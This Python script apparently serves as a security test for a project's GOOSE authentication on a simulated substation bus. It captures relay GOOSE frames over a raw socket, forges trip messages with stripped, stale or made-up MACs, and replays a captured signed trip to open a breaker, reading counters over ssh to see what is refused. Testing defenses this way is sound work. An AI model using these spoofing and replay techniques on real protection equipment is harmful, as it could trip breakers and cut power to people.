#!/usr/bin/env python3
"""Spoofed and replayed GOOSE trips from another machine on the station bus.

Runs on a Linux host attached to the same Ethernet segment as the QNX target
(for QEMU: the bridge the target's tap is on), as root (raw AF_PACKET socket).
It is the attacker the GOOSE authentication (docs/SECURITY.md, "GOOSE
authentication") is meant to stop: it can see and send every frame on the
wire, but does not hold the key.

  A1  forged trip, no MAC: a captured relay GOOSE with Trip set to TRUE and a
      new stNum, the security trailer removed
  A2  forged trip, the captured trailer kept (its MAC no longer matches)
  A3  forged trip signed with a key the attacker made up (same key id)
  --  a real fault: the relay trips the breaker over signed GOOSE (captured)
  A4  replay of that captured, validly signed trip frame, unchanged
  A5  the same replay sent to a freshly restarted breaker (no counter kept)

For each row it reads /dev/gridtrip/breaker and /dev/gridtrip/plant over ssh
and reports whether the breaker opened and which refusal counter moved.

Usage: goose_attack.py <target ip> --if br1 [--phase on|off] [--restart-cmd "..."]
"""
import argparse
import hashlib
import hmac
import json
import os
import socket
import struct
import subprocess
import sys
import time

ETH_GOOSE = 0x88B8
RELAY_APPID = 0x0001
SSH = ["ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null", "-o", "LogLevel=ERROR",
       "-o", "BatchMode=yes", "-o", "ConnectTimeout=8"]
if os.environ.get("GT_SSH_KEY"):
    SSH += ["-i", os.environ["GT_SSH_KEY"]]

OUT = []


def log(s=""):
    print(s, flush=True)
    OUT.append(s)


def sh(ip, cmd, timeout=30):
    r = subprocess.run(SSH + [f"root@{ip}", cmd], capture_output=True, text=True, timeout=timeout)
    return r.stdout


def node(ip, n):
    return json.loads(sh(ip, f"cat /dev/gridtrip/{n}"))


# ---------------- BER helpers (GOOSE APDU) ----------------

def ber_len(b, i):
    """Returns (length, header bytes used) at b[i]."""
    if b[i] < 0x80:
        return b[i], 1
    n = b[i] & 0x7F
    return int.from_bytes(b[i + 1:i + 1 + n], "big"), 1 + n


def pdu_offset(f):
    """Offset of APPID and the GOOSE PDU length (header Length), or None."""
    h = 12
    if f[12:14] == b"\x81\x00":
        h += 4
    if f[h:h + 2] != b"\x88\xb8":
        return None
    h += 2
    return h, int.from_bytes(f[h + 2:h + 4], "big")


def parse(f):
    """Splits a captured frame into (eth header, pdu, trailer) and reads a few fields."""
    h, l = pdu_offset(f)
    pdu = f[h:h + l]
    trailer = f[h + l:h + l + 28]
    info = {"appid": int.from_bytes(pdu[0:2], "big"), "has_trailer": trailer[:2] == b"\x62\x06" and len(trailer) == 28}
    apdu = pdu[8:]
    i = 1
    alen, n = ber_len(apdu, i)
    i += n
    end = i + alen
    while i < end:
        tag = apdu[i]
        ln, n = ber_len(apdu, i + 1)
        v = i + 1 + n
        if tag == 0x85:
            info["stNum"] = int.from_bytes(apdu[v:v + ln], "big"); info["_st"] = (8 + v, ln)
        elif tag == 0x86:
            info["sqNum"] = int.from_bytes(apdu[v:v + ln], "big"); info["_sq"] = (8 + v, ln)
        elif tag == 0xAB:
            # allData: first element is Trip (BOOLEAN, tag 0x83 len 1)
            if apdu[v] == 0x83 and apdu[v + 1] == 1:
                info["trip"] = apdu[v + 2]; info["_trip"] = 8 + v + 2
        i = v + ln
    return f[:h], pdu, trailer, info


def forge(f, trip=1):
    """The captured frame with Trip set, stNum + 1 and sqNum 0, no trailer."""
    eth, pdu, trailer, info = parse(f)
    p = bytearray(pdu)
    p[info["_trip"]] = 0x01 if trip else 0x00
    o, ln = info["_st"]
    p[o:o + ln] = ((info["stNum"] + 1) % (1 << (8 * ln))).to_bytes(ln, "big")
    o, ln = info["_sq"]
    p[o:o + ln] = b"\x00" * ln
    return bytes(eth), bytes(p), trailer


def sign(pdu, key, key_id, counter):
    t = bytes([0x62, 0x06, 1, key_id]) + counter.to_bytes(8, "big")
    mac = hmac.new(key, pdu + t, hashlib.sha256).digest()[:16]
    return t + mac


def tagged(eth):
    """Puts back the 802.1Q tag (priority 4, VLAN 0) the host's capture stripped."""
    if eth[12:14] == b"\x81\x00":
        return eth
    return eth[:12] + b"\x81\x00\x80\x00" + eth[12:]


# ---------------- wire ----------------

class Wire:
    def __init__(self, ifname):
        self.s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
        self.s.bind((ifname, 0))
        self.s.settimeout(0.05)
        self.ifname = ifname

    def capture(self, seconds, want=None, appid=RELAY_APPID):
        """Relay GOOSE frames seen in the next seconds; stops early when want(info) is true."""
        got = []
        t0 = time.time()
        while time.time() - t0 < seconds:
            try:
                f = self.s.recv(2048)
            except socket.timeout:
                continue
            po = pdu_offset(f) if len(f) > 26 else None
            if not po:
                continue
            try:
                _, _, _, info = parse(f)
            except (IndexError, ValueError):
                continue
            if info["appid"] != appid:
                continue
            got.append((f, info))
            if want and want(info):
                break
        return got

    def send(self, frame, times=1, gap=0.004):
        for _ in range(times):
            self.s.send(frame)
            time.sleep(gap)


# ---------------- rows ----------------

def snapshot(ip):
    b = node(ip, "breaker")
    p = node(ip, "plant")
    return b, p


def refused(b):
    a = b.get("auth") or {}
    r = dict(a.get("refused") or {})
    r["accepted"] = a.get("accepted", 0)
    return r


def diff(r1, r0):
    return {k: r1.get(k, 0) - r0.get(k, 0) for k in r1 if r1.get(k, 0) != r0.get(k, 0)}


def restore(ip):
    """Close the feeder breaker again if an attack opened it (operator command)."""
    for _ in range(20):
        b, p = snapshot(ip)
        if p["own_closed"] and b["own_closed"]:
            return True
        sh(ip, "echo close_own > /dev/gridtrip/breaker")
        time.sleep(0.5)
    return False


def row(ip, w, name, frame, results, times=3):
    b0, p0 = snapshot(ip)
    r0 = refused(b0)
    ops0 = b0["ops"]["open_own"]
    w.send(frame, times)
    time.sleep(1.0)
    b1, p1 = snapshot(ip)
    opened = b1["ops"]["open_own"] > ops0 or not p1["own_closed"]
    d = diff(refused(b1), r0)
    verdict = "ALLOWED: the breaker opened" if opened else "REFUSED: the breaker stayed closed"
    log(f"{name:60} {verdict}; breaker counters moved: {d or 'none'}")
    results.append({"row": name, "opened": opened, "counters": d,
                    "last_refused": (b1.get("auth") or {}).get("last_refused")})
    if opened:
        restore(ip)
    return opened


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("ip")
    ap.add_argument("--if", dest="ifname", default="br1")
    ap.add_argument("--phase", default="on", help="label: on (authentication on) or off")
    ap.add_argument("--restart-breaker", default=None, help="command run on the target to restart gt-breaker (A5)")
    ap.add_argument("--json", default=None)
    a = ap.parse_args()
    ip = a.ip
    w = Wire(a.ifname)
    results = []
    b, p = snapshot(ip)
    log(f"phase: authentication {a.phase}; breaker auth: {json.dumps({k: (b.get('auth') or {}).get(k) for k in ('enabled', 'key_id', 'mac', 'window_ms')})}")
    log(f"attacker: {socket.gethostname()} on {a.ifname}, raw AF_PACKET socket, no key")
    restore(ip)

    cap = w.capture(3.0)
    idle = [f for f, i in cap if i.get("trip") == 0]
    if not idle:
        log("no relay GOOSE captured on the wire: is the target on this segment?")
        return 2
    f = idle[-1]
    _, _, tr, info = parse(f)
    log(f"captured {len(cap)} relay GOOSE frames (APPID 0x{info['appid']:04x}, stNum {info['stNum']}, Trip {info['trip']}), "
        f"security trailer present: {info['has_trailer']}")

    eth, pdu, trailer = forge(f)
    eth = tagged(eth)
    row(ip, w, "A1 forged trip, no MAC", eth + pdu, results)
    if info["has_trailer"]:
        row(ip, w, "A2 forged trip, captured trailer kept (stale MAC)", eth + pdu + trailer, results)
        made_up = os.urandom(32)
        row(ip, w, "A3 forged trip signed with a made up key, same key id", eth + pdu + sign(pdu, made_up, trailer[3], time.time_ns() // 1000), results)

    # a real fault: the relay trips over GOOSE; capture its first Trip frame
    restore(ip)
    b0, p0 = snapshot(ip)
    ops0 = b0["ops"]
    r0 = refused(b0)
    sh(ip, "echo 'fault 3PH 0.1 0 0 temp' > /dev/gridtrip/plant")
    cap = w.capture(3.0, want=lambda i: i.get("trip") == 1)
    trips = [x for x, i in cap if i.get("trip") == 1]
    time.sleep(2.5)
    b1, p1 = snapshot(ip)
    real_ok = b1["ops"]["open_own"] == ops0["open_own"] + 1 and b1["ops"]["close_own"] == ops0["close_own"] + 1 and p1["own_closed"]
    log(f"{'-- real fault: relay trips over GOOSE, then recloses':60} {'WORKED: opened once, reclosed' if real_ok else 'DID NOT WORK'}; "
        f"breaker counters moved: {diff(refused(b1), r0) or 'none'}")
    results.append({"row": "real fault", "worked": real_ok, "counters": diff(refused(b1), r0)})
    if not trips:
        log("no Trip frame captured during the real fault")
        return 1
    tf = trips[0]
    restore(ip)
    time.sleep(1.0)
    # replay: the frame exactly as captured (802.1Q tag put back)
    eth_t, pdu_t, tr_t, _ = parse(tf)
    replay = tagged(eth_t) + pdu_t + tr_t
    row(ip, w, "A4 replay of the captured real trip, unchanged", replay, results)
    if a.restart_breaker:
        sh(ip, a.restart_breaker)
        time.sleep(3.0)
        restore(ip)
        row(ip, w, "A5 the same replay to a freshly restarted breaker", replay, results)

    b, p = snapshot(ip)
    log(f"breaker auth at the end: {json.dumps(b.get('auth'))}")
    if a.json:
        with open(a.json, "w") as fh:
            json.dump({"phase": a.phase, "rows": results, "lines": OUT}, fh, indent=1)
    return 0


if __name__ == "__main__":
    sys.exit(main())
